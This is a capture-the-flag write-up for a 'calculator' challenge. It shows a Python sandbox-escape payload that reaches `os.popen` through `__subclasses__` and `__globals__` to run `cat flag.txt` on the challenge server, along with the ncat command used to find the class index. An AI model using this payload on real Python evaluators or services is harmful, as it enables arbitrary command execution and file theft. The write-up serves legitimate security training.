# alla hassiba

**Flag:** `Alphactf{gg_you_broke_up_the_calculator}`

Builtins are gone, but attribute access and calls are allowed, so walk from `()` to `os.popen`.

`os._wrap_close` is a class defined in the `os` module, so its `__init__.__globals__` is the `os` module's namespace, which holds `popen` (run a shell command). Find its index (line number - 1):

```bash
echo "().__class__.__base__.__subclasses__()" | ncat --ssl misc-calculator.challs.alphabit.club 9305 \
  | grep -o "<class '[^']*'>" | grep -n _wrap_close
```

Payload (replace `IDX`):

```python
().__class__.__base__.__subclasses__()[IDX].__init__.__globals__['popen']('cat flag.txt').read()
```
